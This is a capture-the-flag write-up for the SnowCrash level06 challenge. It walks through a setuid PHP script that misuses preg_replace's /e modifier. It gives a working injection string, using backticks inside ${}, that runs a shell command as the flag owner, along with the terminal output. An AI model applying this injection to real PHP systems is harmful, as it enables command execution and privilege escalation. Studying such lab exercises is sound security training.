Here we have a setuid binary owned by `flag06` and a php file also owned by `flag06`.

level06.php (we all hate php (did you know that php stands for "php hypertext preprocessor"?))

```php
#!/usr/bin/php
<?php
function y($m) { $m = preg_replace("/\./", " x ", $m); $m = preg_replace("/@/", " y", $m); return $m; }
function x($y, $z) { $a = file_get_contents($y); $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a); $a = preg_replace("/\[/", "(", $a); $a = preg_replace("/\]/", ")", $a); return $a; }
$r = x($argv[1], $argv[2]); print $r;
?>
```

It looks like it opens the file given as the first argument and uses regex to replace some of the content.

- The pattern `[x $?]` is replaced by `y("$?")` where `$?` is a greedy match that captures after the first `[x ` and before the last `]`. The `e` modifier (which is deprecated) means that the replacement string is evaluated as PHP code after the replacement, so `y("$?")` will be executed as PHP code.
- The pattern `[` is replaced by `(` and the pattern `]` is replaced by `)`.

The `y` function replaces all occurrences of `.` with `x` and all occurrences of `@` with ` y`.

Finally it prints the results.

Attempting to execute some commands 'inline', we try some uses of the `${}` syntaxe and the `` ` ` `` operator gives us the result with the syntax ``[x ${`getflag`}]``

```bash
level06@SnowCrash:~$ echo '[x ${getflag}]' > /tmp/inject ; chmod 777 /tmp/inject ; ./level06 /tmp/inject
PHP Notice:  Undefined variable: getflag in /home/user/level06/level06.php(4) : regexp code on line 1

level06@SnowCrash:~$ echo '[x ${`getflag`}]' > /tmp/inject ; chmod 777 /tmp/inject ; ./level06 /tmp/inject
PHP Notice:  Undefined variable: Check flag.Here is your token :
```
